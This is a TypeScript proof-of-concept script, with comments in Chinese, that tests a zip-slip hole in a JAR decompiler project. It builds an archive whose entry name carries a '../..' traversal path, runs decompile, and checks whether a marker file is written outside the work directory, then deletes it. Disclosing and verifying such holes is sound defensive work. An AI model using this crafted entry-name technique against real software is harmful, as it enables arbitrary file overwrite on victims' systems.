// PoC #2 (Zip-slip / 越界任意文件写入)
// 恶意 JAR 条目名 '../..' 逃逸：反编译时把文件写到 workDir 之外。
// 运行: npx tsx poc/poc-1-zipslip.ts
import { zipSync, strToU8 } from 'fflate';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { existsSync, rmSync, statSync } from 'node:fs';
import { openJarFromBuffer } from '../src/sessions.ts';
import { decompile, availableEngines } from '../src/decompile.ts';

const MARKER_DIR = join(tmpdir(), 'jdec-slip-poc');
const ESCAPED_ENTRY = '../../jdec-slip-poc/poc-write-escaped.txt.class';
const LANDING = join(tmpdir(), 'jdec-slip-poc', 'poc-write-escaped.txt.class');

async function main() {
  rmSync(MARKER_DIR, { recursive: true, force: true });

  // fflate 原样保留 ZIP 条目名；jar.ts 的 openJarBuffer 不做任何 '..' 清洗。
  const jar = zipSync({
    'META-INF/MANIFEST.MF': strToU8('Manifest-Version: 1.0\r\n'),
    [ESCAPED_ENTRY]: strToU8('CAFEBABE fake bytes'),
  });
  const session = await openJarFromBuffer(jar, 'evil.jar');
  console.log('engines installed:', availableEngines().join(', ') || '(none)');

  // 反编译触发 runEngine：先写文件（写发生在 spawn java 之前），后调用引擎。
  const escapedName = ESCAPED_ENTRY.replace(/\.class$/i, '');
  const res = await decompile(session, escapedName).catch((e) => 'err: ' + (e as Error).message);
  console.log('decompile() ->', String(res).slice(0, 160));

  const escaped = existsSync(LANDING);
  console.log('\n--- ZIP-SLIP ---');
  console.log('JAR entry name :', JSON.stringify(ESCAPED_ENTRY));
  console.log('landing (escape):', LANDING);
  if (escaped) {
    console.log('CONFIRMED: 文件被写入 workDir 之外:', LANDING, '(', statSync(LANDING).size, 'bytes )');
  } else {
    console.log('NOT TRIGGERED: 写入未越界（可能已被修复）');
  }
  rmSync(MARKER_DIR, { recursive: true, force: true });
  console.log('marker dir cleaned.');
}

main().catch((e) => {
  rmSync(MARKER_DIR, { recursive: true, force: true });
  console.error('FATAL', e);
  process.exit(1);
});
